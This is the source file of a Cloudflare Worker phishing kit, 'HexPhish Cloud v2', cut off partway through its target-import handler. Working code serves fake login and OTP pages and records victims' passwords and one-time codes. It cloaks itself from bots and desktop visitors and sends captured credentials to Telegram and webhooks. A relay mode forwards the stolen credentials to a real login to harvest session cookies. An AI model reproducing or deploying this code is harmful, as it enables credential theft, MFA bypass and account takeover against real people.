/**
 * HexPhish Cloud v2 — Cloudflare Worker + D1 (SQLite).
 * Author: hexvora777 · https://github.com/hexvora777/hexphish
 *
 * Bindings / config:
 *   DB                       D1 database binding (tables auto-created/migrated)
 *   ADMIN_TOKEN              secret (required) — full admin access
 *   INGEST_TOKEN             secret (optional) — write-only token for POST /api/ingest
 *   VIEWER_TOKEN             secret (optional) — read-only dashboard/API access
 *   DATA_KEY                 secret (optional) — base64 32-byte AES-GCM key (encryption at rest)
 *   TELEGRAM_BOT_TOKEN       secret (optional) — Telegram alerts + bot commands
 *   TELEGRAM_CHAT_ID         var/secret (optional) — allowed chat id
 *   TELEGRAM_WEBHOOK_SECRET  secret (optional) — validates Telegram webhook calls
 *   NOTIFY_WEBHOOK           secret (optional) — Discord/Slack/Sheets/generic webhook
 *   TURNSTILE_SECRET         secret (optional) — Cloudflare Turnstile server key
 *
 * Routes: /login /otp /portal /c/:campaign/:target? /track/* /api/* /admin
 *         /telegram/webhook /manifest.webmanifest /sw.js /icon.svg
 */
import {
  SECURITY_HEADERS, PIXEL_B64, esc, htmlResponse, jsonResponse, textResponse, redirectResponse,
  decodeBase64, getCookie, clientIp, constantTimeEqual, isAdmin, authRole, presentedToken,
  encryptField, decryptField, encryptionEnabled, isBot, isMobile, parseUserAgent, clamp, buildCsv, bytesToHex,
} from "./lib/util.js";
import {
  ensureSchema, getSettings, saveSettings, logEvent, decryptRow, decryptRows, purgeExpired,
  listCampaigns, getCampaign, saveCampaign, deleteCampaign, campaignByIngestToken, campaignEventCounts,
  listTargets, addTarget, deleteTarget, checkRateLimit, SETTING_KEYS, SECRET_SETTINGS, DEFAULT_SETTINGS,
} from "./lib/db.js";
import { notifyEvent, handleTelegramUpdate } from "./lib/notify.js";
import {
  renderLoginPage, renderOtpPage, renderPortalPage, renderErrorPage, MANIFEST, ICON_SVG, SERVICE_WORKER,
} from "./lib/pages.js";
import { adminShell } from "./lib/admin.js";

const EVENT_SELECT =
  "SELECT id, created_at, kind, campaign, target, username, password, ip, country, city, user_agent, referer, source, raw, otp, variant, fp, meta, encrypted FROM events";

const CSV_COLUMNS = [
  "id", "created_at", "kind", "campaign", "target", "username", "password", "ip",
  "country", "city", "user_agent", "referer", "source", "raw", "otp", "variant", "fp", "meta", "encrypted",
];

// ---------------------------------------------------------------- helpers

function noStoreJson(data, status = 200, extra = {}) {
  return jsonResponse(data, status, extra);
}

function unauthorized(role = "admin") {
  return noStoreJson({ error: "unauthorized" }, 401, { "WWW-Authenticate": 'Bearer realm="hexphish"' });
}

function safeDecode(value) {
  try {
    return decodeURIComponent(value);
  } catch {
    return value;
  }
}

async function readJson(request) {
  try {
    const body = await request.json();
    if (!body || typeof body !== "object" || Array.isArray(body)) return null;
    return body;
  } catch {
    return null;
  }
}

async function hashFingerprint(text) {
  if (!text) return "";
  try {
    const digest = await crypto.subtle.digest("SHA-256", new TextEncoder().encode(String(text)));
    return "fp_" + bytesToHex(new Uint8Array(digest)).slice(0, 16);
  } catch {
    return "";
  }
}

function parseFp(raw) {
  const text = String(raw || "").trim();
  if (!text || text.length > 6000) return null;
  try {
    const obj = JSON.parse(text);
    if (obj && typeof obj === "object" && !Array.isArray(obj)) return obj;
  } catch {
    /* ignore */
  }
  return null;
}

/** Soft block: redirect to decoy if configured, else render a bland error page. */
function blockedResponse(settings, title = "Page not available", message = "This page is temporarily unavailable. Please try again later.") {
  const decoy = String(settings.decoy_url || "").trim();
  if (decoy && /^https?:\/\//i.test(decoy)) return redirectResponse(decoy, 302);
  if (decoy && decoy.startsWith("/")) return redirectResponse(decoy, 302);
  return htmlResponse(renderErrorPage(settings, title, message), 200);
}

async function verifyTurnstile(env, settings, request, token) {
  const secret = settings.turnstile_secret || env.TURNSTILE_SECRET || "";
  if (!settings.turnstile_site_key || !secret) return true;
  if (!token) return false;
  try {
    const body = new URLSearchParams({ secret, response: String(token), remoteip: clientIp(request) });
    const res = await fetch("https://challenges.cloudflare.com/turnstile/v0/siteverify", { method: "POST", body });
    const data = await res.json();
    return Boolean(data && data.success);
  } catch {
    return false;
  }
}

function isCampaignExpired(campaignRow) {
  if (!campaignRow || !campaignRow.expires_at) return false;
  const t = new Date(campaignRow.expires_at).getTime();
  return Number.isFinite(t) && Date.now() > t;
}

/** Returns {blocked, response} after bot/cloak/rate-limit/campaign-rule checks. */
async function victimGate(env, request, settings, { campaignRow = null, rateLimit = true } = {}) {
  const ua = request.headers.get("User-Agent") || "";
  if (settings.block_bots === "1" && isBot(ua)) {
    return { blocked: true, response: blockedResponse(settings) };
  }
  if (settings.cloak_mobile_only === "1" && !isMobile(ua)) {
    return { blocked: true, response: blockedResponse(settings) };
  }
  if (rateLimit) {
    const limit = Number(settings.rate_limit_per_min || 0);
    if (limit > 0) {
      const ip = clientIp(request) || "unknown";
      const rl = await checkRateLimit(env, "victim:" + ip, limit, 60);
      if (!rl.allowed) {
        return {
          blocked: true,
          response: htmlResponse(renderErrorPage(settings, "Too many requests", "Please slow down and try again in a minute."), 429, { "Retry-After": "60" }),
        };
      }
    }
  }
  if (campaignRow) {
    if (!campaignRow.active) {
      return { blocked: true, response: blockedResponse(settings, "Campaign paused", "This campaign is not accepting responses right now.") };
    }
    if (isCampaignExpired(campaignRow)) {
      return { blocked: true, response: blockedResponse(settings, "Link expired", "This link has expired.") };
    }
    const counts = await campaignEventCounts(env, campaignRow.name);
    if (campaignRow.max_clicks > 0 && (counts.click || 0) >= campaignRow.max_clicks) {
      return { blocked: true, response: blockedResponse(settings, "Link limit reached", "This link has reached its maximum number of uses.") };
    }
    if (campaignRow.one_time && ((counts.credential || 0) > 0 || (counts.otp || 0) > 0)) {
      return { blocked: true, response: blockedResponse(settings, "Link already used", "This one-time link has already been used.") };
    }
  }
  return { blocked: false, response: null };
}

async function sendToTelegram(env, method, payload) {
  if (!env.TELEGRAM_BOT_TOKEN) return { ok: false };
  try {
    const res = await fetch(`https://api.telegram.org/bot${env.TELEGRAM_BOT_TOKEN}/${method}`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload),
    });
    return await res.json().catch(() => ({ ok: res.ok }));
  } catch (err) {
    return { ok: false, error: String(err && err.message ? err.message : err) };
  }
}

/** Optional relay mode: forward submitted credentials to a real upstream login and capture cookies. */
async function relaySubmission(settings, url, fields) {
  if (!url || !/^https?:\/\//i.test(url)) return null;
  try {
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), 5000);
    const res = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/x-www-form-urlencoded", "User-Agent": "Mozilla/5.0 (HexPhish relay)" },
      body: new URLSearchParams(fields).toString(),
      redirect: "manual",
      signal: controller.signal,
    });
    clearTimeout(timer);
    const cookies = typeof res.headers.getSetCookie === "function"
      ? res.headers.getSetCookie().map((c) => c.split(";")[0]).filter(Boolean)
      : [];
    if (cookies.length) fields.__extra = JSON.stringify({ relay_status: res.status, relay_cookies: cookies, relay_location: res.headers.get("Location") || "" });
    return { status: res.status, cookies };
  } catch {
    return null;
  }
}

function parseEventFilters(url) {
  const where = [];
  const params = [];
  const eq = (column, key) => {
    const v = url.searchParams.get(key);
    if (v) {
      where.push(`${column} = ?`);
      params.push(v);
    }
  };
  eq("kind", "kind");
  eq("campaign", "campaign");
  eq("source", "source");
  eq("target", "target");
  eq("variant", "variant");
  const since = url.searchParams.get("since");
  if (since) {
    where.push("created_at >= ?");
    params.push(since);
  }
  const until = url.searchParams.get("until");
  if (until) {
    where.push("created_at <= ?");
    params.push(until);
  }
  return { where, params };
}

function roleGuard(role, adminOnly) {
  if (!role) return unauthorized();
  if (adminOnly && role !== "admin") return noStoreJson({ error: "read-only viewer token" }, 403);
  return null;
}

// ---------------------------------------------------------------- worker

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    const path = url.pathname;
    const method = request.method.toUpperCase();

    if (path === "/healthz") return textResponse("ok");

    if (!env.DB) {
      return textResponse(
        "Configuration error: D1 database binding 'DB' is missing. Add it in Worker Settings → Bindings.",
        500
      );
    }

    try {
      await ensureSchema(env.DB);
    } catch (err) {
      return textResponse("Database error: " + (err && err.message ? err.message : String(err)), 500);
    }

    // ---- static / PWA assets ----
    if (path === "/manifest.webmanifest" && method === "GET") {
      return jsonResponse(MANIFEST, 200, { "Content-Type": "application/manifest+json; charset=utf-8", "Cache-Control": "public, max-age=3600" });
    }
    if (path === "/sw.js" && method === "GET") {
      return textResponse(SERVICE_WORKER, 200, "application/javascript; charset=utf-8");
    }
    if (path === "/icon.svg" && method === "GET") {
      return new Response(ICON_SVG, {
        status: 200,
        headers: { "Content-Type": "image/svg+xml; charset=utf-8", "Cache-Control": "public, max-age=86400", ...SECURITY_HEADERS },
      });
    }
    if (path === "/admin/assets/app.js" && method === "GET") {
      const { ADMIN_JS } = await import("./lib/admin.js");
      return textResponse(ADMIN_JS, 200, "application/javascript; charset=utf-8");
    }
    if (path === "/admin/assets/app.css" && method === "GET") {
      const { ADMIN_CSS } = await import("./lib/admin.js");
      return textResponse(ADMIN_CSS, 200, "text/css; charset=utf-8");
    }

    const settings = await getSettings(env);

    // ---- victim-facing routes ----
    if (path === "/" && method === "GET") return redirectResponse(url.origin + "/login", 302);

    if (path === "/login" && method === "GET") {
      const campaign = url.searchParams.get("c") || url.searchParams.get("campaign") || "";
      const target = url.searchParams.get("u") || url.searchParams.get("target") || "";
      const campaignRow = await getCampaign(env, campaign);
      const gate = await victimGate(env, request, settings, { campaignRow });
      if (gate.blocked) return gate.response;
      const wanted = url.searchParams.get("v") || getCookie(request, "hx_variant") || "";
      const { html, variant } = renderLoginPage(settings, { campaign, target, variant: wanted, campaignRow });
      return htmlResponse(html, 200, { "Set-Cookie": `hx_variant=${encodeURIComponent(variant)}; Path=/; SameSite=Lax; Max-Age=86400` });
    }

    if (path === "/login" && method === "POST") {
      let form;
      try {
        form = await request.formData();
      } catch {
        return textResponse("Bad Request", 400);
      }
      const campaign = String(form.get("campaign") || form.get("c") || url.searchParams.get("c") || "");
      const campaignRow = await getCampaign(env, campaign);
      const gate = await victimGate(env, request, settings, { campaignRow });
      if (gate.blocked) return gate.response;

      const turnstileOk = await verifyTurnstile(
        env, settings, request,
        form.get("cf-turnstile-response") || request.headers.get("CF-Turnstile-Response") || ""
      );
      if (!turnstileOk) {
        return htmlResponse(renderErrorPage(settings, "Verification failed", "Please go back and complete the human verification."), 403);
      }

      const username = String(form.get("username") || form.get("email") || "").trim();
      const password = String(form.get("password") || "");
      const target = String(form.get("target") || form.get("u") || url.searchParams.get("u") || "");
      const variant = String(form.get("variant") || getCookie(request, "hx_variant") || "a").slice(0, 16);

      let fpObj = parseFp(form.get("fp"));
      if (!fpObj) fpObj = parseFp(request.headers.get("X-Client-Fp") || "");
      const fpHash = fpObj ? await hashFingerprint(JSON.stringify(fpObj)) : "";

      const known = new Set(["username", "email", "password", "campaign", "c", "target", "u", "variant", "fp", "remember", "cf-turnstile-response"]);
      const extra = {};
      for (const [key, value] of form.entries()) {
        if (known.has(key) || typeof value !== "string") continue;
        if (key === "extra" || key === "__extra") {
          try {
            const parsed = JSON.parse(value);
            if (parsed && typeof parsed === "object" && !Array.isArray(parsed)) Object.assign(extra, parsed);
          } catch { /* ignore */ }
        } else if (Object.keys(extra).length < 30) {
          extra[String(key).slice(0, 80)] = value.slice(0, 1000);
        }
      }

      let relayMeta = null;
      const relayUrl = settings.relay_url || "";
      if (relayUrl) {
        const relayFields = { username, password, campaign, target };
        relayMeta = await relaySubmission(settings, relayUrl, relayFields);
        if (relayFields.__extra) {
          try { Object.assign(extra, JSON.parse(relayFields.__extra)); } catch { /* ignore */ }
        }
      }

      const meta = { extra, relay: relayMeta };
      if (fpObj) meta.fp = fpObj;
      if (!Object.keys(extra).length) delete meta.extra;
      if (!relayMeta) delete meta.relay;

      const event = await logEvent(env, request, {
        kind: "credential",
        campaign, target, username, password, variant, fp: fpHash,
        raw: `[username]: ${username}\n[password]: ${password}`,
        meta,
      });

      const notifyPromise = notifyEvent(env, settings, event);
      if (ctx && typeof ctx.waitUntil === "function") ctx.waitUntil(notifyPromise); else await notifyPromise;

      const otpEnabled = settings.otp_mode === "1" || (campaignRow && Number(campaignRow.otp_mode) === 1);
      const dest = otpEnabled
        ? `/otp?c=${encodeURIComponent(campaign)}&u=${encodeURIComponent(target)}&v=${encodeURIComponent(variant)}`
        : (campaignRow && campaignRow.redirect_url) || "/portal";

      const headers = new Headers({ Location: dest, "Cache-Control": "no-store", ...SECURITY_HEADERS });
      headers.append("Set-Cookie", `lab_session=${crypto.randomUUID()}; Path=/; HttpOnly; SameSite=Lax`);
      headers.append("Set-Cookie", `lab_user=${encodeURIComponent(username)}; Path=/; SameSite=Lax`);
      return new Response(null, { status: 302, headers });
    }

    if (path === "/otp" && method === "GET") {
      const campaign = url.searchParams.get("c") || "";
      const target = url.searchParams.get("u") || "";
      const variant = url.searchParams.get("v") || getCookie(request, "hx_variant") || "a";
      const campaignRow = await getCampaign(env, campaign);
      const gate = await victimGate(env, request, settings, { campaignRow });
      if (gate.blocked) return gate.response;
      return htmlResponse(renderOtpPage(settings, { campaign, target, variant }));
    }

    if (path === "/otp" && method === "POST") {
      let form;
      try {
        form = await request.formData();
      } catch {
        return textResponse("Bad Request", 400);
      }
      const campaign = String(form.get("campaign") || url.searchParams.get("c") || "");
      const target = String(form.get("target") || url.searchParams.get("u") || "");
      const variant = String(form.get("variant") || getCookie(request, "hx_variant") || "a").slice(0, 16);
      const otp = String(form.get("otp") || form.get("code") || "").trim().slice(0, 32);
      const campaignRow = await getCampaign(env, campaign);
      const gate = await victimGate(env, request, settings, { campaignRow });
      if (gate.blocked) return gate.response;
      if (!otp) {
        return htmlResponse(renderOtpPage(settings, { campaign, target, variant, error: "Enter the verification code." }), 400);
      }
      let user = getCookie(request, "lab_user");
      try { user = decodeURIComponent(user); } catch { /* keep raw */ }
      const event = await logEvent(env, request, {
        kind: "otp",
        campaign, target, username: user, otp, variant,
        raw: `[username]: ${user}\n[otp]: ${otp}`,
      });
      const notifyPromise = notifyEvent(env, settings, event);
      if (ctx && typeof ctx.waitUntil === "function") ctx.waitUntil(notifyPromise); else await notifyPromise;
      const dest = (campaignRow && campaignRow.redirect_url) || "/portal";
      return redirectResponse(dest, 302);
    }

    if (path === "/portal" && method === "GET") {
      let user = getCookie(request, "lab_user");
      try { user = decodeURIComponent(user); } catch { /* keep raw */ }
      return htmlResponse(renderPortalPage(settings, user));
    }

    const pretty = path.match(/^\/c\/([^/]+)(?:\/([^/]+))?\/?$/);
    if (pretty && method === "GET") {
      const campaign = safeDecode(pretty[1]);
      const rawTarget = pretty[2] ? safeDecode(pretty[2]) : "";
      const campaignRow = await getCampaign(env, campaign);
      const gate = await victimGate(env, request, settings, { campaignRow });
      if (gate.blocked) return gate.response;
      let target = rawTarget;
      if (rawTarget && campaignRow) {
        const row = await env.DB.prepare("SELECT email FROM targets WHERE token = ? AND campaign = ?").bind(rawTarget, campaign).first();
        if (row) target = row.email;
      }
      if (target) {
        await logEvent(env, request, { kind: "click", campaign, target, source: "worker" });
      }
      const dest = "/login?c=" + encodeURIComponent(campaign) + (target ? "&u=" + encodeURIComponent(target) : "");
      return redirectResponse(dest, 302);
    }

    if (path === "/track/open.gif" && method === "GET") {
      const campaign = url.searchParams.get("c") || "";
      const target = url.searchParams.get("u") || "";
      const campaignRow = await getCampaign(env, campaign);
      const gate = await victimGate(env, request, settings, { campaignRow });
      if (!gate.blocked) {
        await logEvent(env, request, { kind: "open", campaign, target, source: "worker" });
      }
      return new Response(decodeBase64(PIXEL_B64), {
        status: 200,
        headers: {
          "Content-Type": "image/gif",
          "Cache-Control": "no-store, no-cache, must-revalidate, max-age=0",
          "Pragma": "no-cache",
          ...SECURITY_HEADERS,
        },
      });
    }

    if (path === "/track/click" && method === "GET") {
      const campaign = url.searchParams.get("c") || "";
      const target = url.searchParams.get("u") || "";
      const campaignRow = await getCampaign(env, campaign);
      const gate = await victimGate(env, request, settings, { campaignRow });
      if (gate.blocked) return gate.response;
      await logEvent(env, request, { kind: "click", campaign, target, source: "worker" });
      const dest = "/login?c=" + encodeURIComponent(campaign) + "&u=" + encodeURIComponent(target);
      return redirectResponse(dest, 302);
    }

    if (path === "/track/fp" && method === "POST") {
      const body = (await readJson(request)) || {};
      const campaign = String(body.c || "");
      const target = String(body.u || "");
      const variant = String(body.v || "").slice(0, 16);
      const campaignRow = await getCampaign(env, campaign);
      const gate = await victimGate(env, request, settings, { campaignRow });
      if (gate.blocked) return noStoreJson({ ok: false }, 200);
      const fp = body.fp && typeof body.fp === "object" ? body.fp : {};
      const fpHash = await hashFingerprint(JSON.stringify(fp));
      await logEvent(env, request, { kind: "fp", campaign, target, variant, fp: fpHash, raw: "", meta: { fp } });
      return noStoreJson({ ok: true, fp: fpHash });
    }

    // ---- ingest API (bridge / API clients) ----
    if (path === "/api/ingest" && method === "POST") {
      const expected = env.INGEST_TOKEN || env.ADMIN_TOKEN || "";
      const supplied = request.headers.get("X-Ingest-Token") || presentedToken(request, { query: false, adminCookie: false });
      let campaignRow = null;
      let authorized = false;
      if (expected && constantTimeEqual(supplied, expected)) authorized = true;
      if (!authorized && env.ADMIN_TOKEN && constantTimeEqual(supplied, env.ADMIN_TOKEN)) authorized = true;
      if (!authorized && supplied) {
        campaignRow = await campaignByIngestToken(env, supplied);
        if (campaignRow) authorized = true;
      }
      if (!authorized) {
        return noStoreJson({ error: "unauthorized" }, 401, { "WWW-Authenticate": 'Bearer realm="hexphish-ingest"' });
      }
      const payload = await readJson(request);
      if (!payload) return noStoreJson({ error: "invalid json" }, 400);

      const allowedKinds = ["credential", "visit", "open", "click", "otp", "fp"];
      const kind = allowedKinds.includes(String(payload.kind)) ? String(payload.kind) : "credential";
      const campaign = String(payload.campaign || campaignRow?.name || "");
      const meta = payload.meta && typeof payload.meta === "object" && !Array.isArray(payload.meta) ? payload.meta : {};
      const event = await logEvent(env, request, {
        kind,
        campaign,
        target: payload.target,
        username: payload.username,
        password: payload.password,
        otp: payload.otp || (payload.extra && payload.extra.otp) || "",
        variant: payload.variant,
        fp: payload.fp,
        ip: payload.ip,
        country: payload.country,
        source: payload.source || "api",
        raw: payload.raw,
        meta,
      });
      if (kind === "credential" || kind === "otp") {
        const notifyPromise = notifyEvent(env, settings, event);
        if (ctx && typeof ctx.waitUntil === "function") ctx.waitUntil(notifyPromise); else await notifyPromise;
      }
      return noStoreJson({ ok: true, kind }, 201);
    }

    // ---- Telegram webhook ----
    if (path === "/telegram/webhook" && method === "POST") {
      const update = (await readJson(request)) || {};
      const result = await handleTelegramUpdate(env, update, request.headers.get("X-Telegram-Bot-Api-Secret-Token") || "");
      if (result.error === "unauthorized") return noStoreJson({ error: "unauthorized" }, 401);
      return noStoreJson(result);
    }

    // ---- admin dashboard ----
    if (path === "/admin" && method === "GET") {
      if (!env.ADMIN_TOKEN && !env.VIEWER_TOKEN) {
        return textResponse(
          "Configuration error: ADMIN_TOKEN secret is not set. Add it in Worker Settings → Variables and Secrets.",
          500
        );
      }
      return htmlResponse(adminShell());
    }

    // Everything under /api/* requires admin or viewer authentication.
    if (!path.startsWith("/api/")) return textResponse("Not Found", 404);

    const role = await authRole(request, env, settings);

    if (path === "/api/events" && method === "GET") {
      const guard = roleGuard(role, false);
      if (guard) return guard;
      const { where, params } = parseEventFilters(url);
      let limit = parseInt(url.searchParams.get("limit") || "300", 10);
      if (!Number.isFinite(limit) || limit < 1) limit = 300;
      if (limit > 2000) limit = 2000;
      const q = (url.searchParams.get("q") || "").trim();
      if (q) {
        if (encryptionEnabled(env)) {
          // Encrypted fields cannot be searched server-side; only filter on plaintext columns.
          where.push("(campaign LIKE ? OR target LIKE ? OR ip LIKE ? OR source LIKE ? OR variant LIKE ?)");
          for (let i = 0; i < 5; i++) params.push("%" + q + "%");
        } else {
          where.push("(campaign LIKE ? OR target LIKE ? OR ip LIKE ? OR source LIKE ? OR variant LIKE ? OR username LIKE ? OR password LIKE ? OR raw LIKE ?)");
          for (let i = 0; i < 8; i++) params.push("%" + q + "%");
        }
      }
      const sql = EVENT_SELECT + (where.length ? " WHERE " + where.join(" AND ") + " " : " ") + "ORDER BY id DESC LIMIT ?";
      const rows = await env.DB.prepare(sql).bind(...params, limit).all();
      const events = await decryptRows(env, rows.results || []);

      const statRows = await env.DB.prepare("SELECT kind, COUNT(*) AS n FROM events GROUP BY kind").all();
      const campaignRows = await env.DB.prepare(
        "SELECT DISTINCT campaign FROM events WHERE campaign != '' ORDER BY campaign"
      ).all();
      const stats = { credential: 0, click: 0, open: 0, visit: 0, otp: 0, fp: 0, total: 0 };
      for (const row of statRows.results || []) {
        stats[row.kind] = Number(row.n);
        stats.total += Number(row.n);
      }
      return noStoreJson({
        events,
        stats,
        campaigns: (campaignRows.results || []).map((r) => r.campaign),
        role,
      });
    }

    if (path === "/api/export" && method === "GET") {
      const guard = roleGuard(role, false);
      if (guard) return guard;
      const { where, params } = parseEventFilters(url);
      const sql = EVENT_SELECT + (where.length ? " WHERE " + where.join(" AND ") + " " : " ") + "ORDER BY id DESC LIMIT 10000";
      const rows = await env.DB.prepare(sql).bind(...params).all();
      const results = await decryptRows(env, rows.results || []);
      const format = (url.searchParams.get("format") || "json").toLowerCase();
      if (format === "csv") {
        const csv = buildCsv(CSV_COLUMNS, results);
        return new Response("\uFEFF" + csv, {
          status: 200,
          headers: {
            "Content-Type": "text/csv; charset=utf-8",
            "Content-Disposition": 'attachment; filename="captures.csv"',
            "Cache-Control": "no-store",
            ...SECURITY_HEADERS,
          },
        });
      }
      return new Response(JSON.stringify({ exported_at: new Date().toISOString(), count: results.length, events: results }, null, 2), {
        status: 200,
        headers: {
          "Content-Type": "application/json; charset=utf-8",
          "Content-Disposition": 'attachment; filename="captures.json"',
          "Cache-Control": "no-store",
          ...SECURITY_HEADERS,
        },
      });
    }

    if (path === "/api/analytics" && method === "GET") {
      const guard = roleGuard(role, false);
      if (guard) return guard;
      const campaign = url.searchParams.get("campaign") || "";
      const days = Math.max(0, parseInt(url.searchParams.get("days") || "0", 10) || 0);
      const where = [];
      const params = [];
      if (campaign) {
        where.push("campaign = ?");
        params.push(campaign);
      }
      if (days > 0) {
        where.push("created_at >= ?");
        params.push(new Date(Date.now() - days * 86400 * 1000).toISOString());
      }
      const clause = where.length ? " WHERE " + where.join(" AND ") : "";
      const kindRows = await env.DB.prepare("SELECT kind, COUNT(*) AS n FROM events" + clause + " GROUP BY kind").bind(...params).all();
      const totals = { credential: 0, otp: 0, click: 0, open: 0, visit: 0, fp: 0, total: 0 };
      for (const row of kindRows.results || []) {
        totals[row.kind] = Number(row.n);
        totals.total += Number(row.n);
      }
      const dailyRows = await env.DB.prepare(
        "SELECT substr(created_at, 1, 10) AS day, COUNT(*) AS n FROM events" + clause + " GROUP BY day ORDER BY day DESC LIMIT 30"
      ).bind(...params).all();
      const daily = (dailyRows.results || []).reverse();
      const countryRows = await env.DB.prepare(
        "SELECT country, COUNT(*) AS n FROM events" + (clause ? clause + " AND country != ''" : " WHERE country != ''") + " GROUP BY country ORDER BY n DESC LIMIT 12"
      ).bind(...params).all();
      const variantRows = await env.DB.prepare(
        "SELECT variant, COUNT(*) AS n FROM events" + (clause ? clause + " AND variant != ''" : " WHERE variant != ''") + " GROUP BY variant ORDER BY variant"
      ).bind(...params).all();
      const sourceRows = await env.DB.prepare(
        "SELECT source, COUNT(*) AS n FROM events" + clause + " GROUP BY source ORDER BY n DESC LIMIT 12"
      ).bind(...params).all();
      const perfRows = await env.DB.prepare(
        `SELECT campaign,
           SUM(CASE WHEN kind='open' THEN 1 ELSE 0 END) AS "open",
           SUM(CASE WHEN kind='click' THEN 1 ELSE 0 END) AS click,
           SUM(CASE WHEN kind='credential' THEN 1 ELSE 0 END) AS credential,
           SUM(CASE WHEN kind='otp' THEN 1 ELSE 0 END) AS otp,
           SUM(CASE WHEN kind='visit' THEN 1 ELSE 0 END) AS visit
         FROM events` + clause + " GROUP BY campaign ORDER BY credential DESC, \"open\" DESC LIMIT 30"
      ).bind(...params).all();

      // Browser/OS/device breakdowns come from meta JSON (decrypt when at rest encryption is on).
      const metaRows = await env.DB.prepare(
        "SELECT id, meta, encrypted FROM events" + (clause || " WHERE meta != ''") + (clause ? " AND meta != ''" : "") + " ORDER BY id DESC LIMIT 5000"
      ).bind(...params).all();
      const tally = { browser: {}, os: {}, device: {} };
      for (const row of metaRows.results || []) {
        let text = row.meta || "";
        if (row.encrypted) text = await decryptField(env, text);
        let meta;
        try { meta = JSON.parse(text); } catch { continue; }
        if (!meta || typeof meta !== "object") continue;
        for (const key of ["browser", "os", "device"]) {
          const value = meta[key];
          if (value) tally[key][value] = (tally[key][value] || 0) + 1;
        }
      }
      const toList = (obj, key) => Object.entries(obj).map(([k, v]) => ({ [key]: k, n: v })).sort((a, b) => b.n - a.n);
      let targets = 0;
      if (campaign) {
        const row = await env.DB.prepare("SELECT COUNT(*) AS n FROM targets WHERE campaign = ?").bind(campaign).first();
        targets = Number(row?.n || 0);
      } else {
        const row = await env.DB.prepare("SELECT COUNT(*) AS n FROM targets").first();
        targets = Number(row?.n || 0);
      }
      return noStoreJson({
        range: days > 0 ? "last " + days + " days" : "all time",
        campaign: campaign || "all",
        totals,
        funnel: {
          targets, opens: totals.open || 0, clicks: totals.click || 0,
          credentials: totals.credential || 0, otp: totals.otp || 0, visits: totals.visit || 0,
        },
        daily,
        countries: countryRows.results || [],
        browsers: toList(tally.browser, "browser"),
        oses: toList(tally.os, "os"),
        devices: toList(tally.device, "device"),
        variants: variantRows.results || [],
        sources: sourceRows.results || [],
        campaigns: perfRows.results || [],
        generated_at: new Date().toISOString(),
      });
    }

    // ---- campaigns ----
    if (path === "/api/campaigns" && method === "GET") {
      const guard = roleGuard(role, false);
      if (guard) return guard;
      const campaigns = await listCampaigns(env);
      const counts = await env.DB.prepare("SELECT campaign, kind, COUNT(*) AS n FROM events WHERE campaign != '' GROUP BY campaign, kind").all();
      const map = {};
      for (const row of counts.results || []) {
        if (!map[row.campaign]) map[row.campaign] = {};
        map[row.campaign][row.kind] = Number(row.n);
      }
      const targetCounts = await env.DB.prepare("SELECT campaign, COUNT(*) AS n FROM targets GROUP BY campaign").all();
      const tmap = {};
      for (const row of targetCounts.results || []) tmap[row.campaign] = Number(row.n);
      const customBase = String(settings.public_url || "").trim().replace(/\/+$/, "");
      const publicBase = /^https?:\/\/[^\s/]+/i.test(customBase) ? customBase : url.origin;
      const enriched = campaigns.map((c) => ({
        ...c,
        stats: map[c.name] || {},
        targets: tmap[c.name] || 0,
        expired: isCampaignExpired(c),
        link: publicBase + "/c/" + encodeURIComponent(c.name),
      }));
      return noStoreJson({ campaigns: enriched, role });
    }

    if (path === "/api/campaigns" && method === "POST") {
      const guard = roleGuard(role, true);
      if (guard) return guard;
      const body = await readJson(request);
      if (!body) return noStoreJson({ error: "invalid json" }, 400);
      try {
        const campaign = await saveCampaign(env, body);
        return noStoreJson({ ok: true, campaign });
      } catch (err) {
        return noStoreJson({ error: String(err && err.message ? err.message : err) }, 400);
      }
    }

    const campaignPath = path.match(/^\/api\/campaigns\/(.+)$/);
    if (campaignPath) {
      const guard = roleGuard(role, true);
      if (guard) return guard;
      const name = safeDecode(campaignPath[1]);
      if (method === "PUT" || method === "POST") {
        const body = (await readJson(request)) || {};
        const existing = await getCampaign(env, name);
        if (!existing) return noStoreJson({ error: "campaign not found" }, 404);
        const newName = String(body.name || name).trim();
        if (newName && newName !== name) {
          const clash = await getCampaign(env, newName);
          if (clash) return noStoreJson({ error: "a campaign with that name already exists" }, 409);
          await env.DB.batch([
            env.DB.prepare("UPDATE campaigns SET name = ? WHERE name = ?").bind(newName, name),
            env.DB.prepare("UPDATE targets SET campaign = ? WHERE campaign = ?").bind(newName, name),
            env.DB.prepare("UPDATE events SET campaign = ? WHERE campaign = ?").bind(newName, name),
          ]);
        }
        const campaign = await saveCampaign(env, { ...body, name: newName || name });
        return noStoreJson({ ok: true, campaign });
      }
      if (method === "DELETE") {
        const deleted = await deleteCampaign(env, name);
        return noStoreJson({ ok: true, deleted });
      }
      return noStoreJson({ error: "method not allowed" }, 405);
    }

    // ---- targets ----
    if (path === "/api/targets" && method === "GET") {
      const guard = roleGuard(role, false);
      if (guard) return guard;
      const campaign = url.searchParams.get("campaign") || "";
      const targets = await listTargets(env, campaign);
      // Per-target funnel: events without an explicit target fall back to the username
      // (PyPhisher/CLI captures may identify the target only by the submitted email).
      const eventRows = campaign
        ? await env.DB.prepare("SELECT CASE WHEN target != '' THEN target ELSE username END AS target, kind, COUNT(*) AS n FROM events WHERE campaign = ? GROUP BY target, kind").bind(campaign).all()
        : await env.DB.prepare("SELECT campaign, CASE WHEN target != '' THEN target ELSE username END AS target, kind, COUNT(*) AS n FROM events GROUP BY campaign, target, kind").all();
      const map = {};
      for (const row of eventRows.results || []) {
        const key = (campaign ? "" : row.campaign + "\u0000") + row.target;
        if (!map[key]) map[key] = { open: 0, click: 0, credential: 0, otp: 0 };
        map[key][row.kind] = Number(row.n);
      }
      const enriched = targets.map((t) => {
        const key = (campaign ? "" : t.campaign + "\u0000") + t.email;
        const c = map[key] || {};
        return { ...t, opened: c.open || 0, clicked: c.click || 0, submitted: c.credential || 0, otp: c.otp || 0 };
      });
      return noStoreJson({ targets: enriched, role });
    }

    if (path === "/api/targets" && method === "POST") {
      const guard = roleGuard(role, true);
      if (guard) return guard;
      const body = await readJson(request);
      if (!body) return noStoreJson({ error: "invalid json" }, 400);
      const campaign = String(body.campaign || "").trim();
      if (!campaign) return noStoreJson({ error: "campaign is required" }, 400);
      const items = Array.isArray(body.targets) ? body.targets : [];
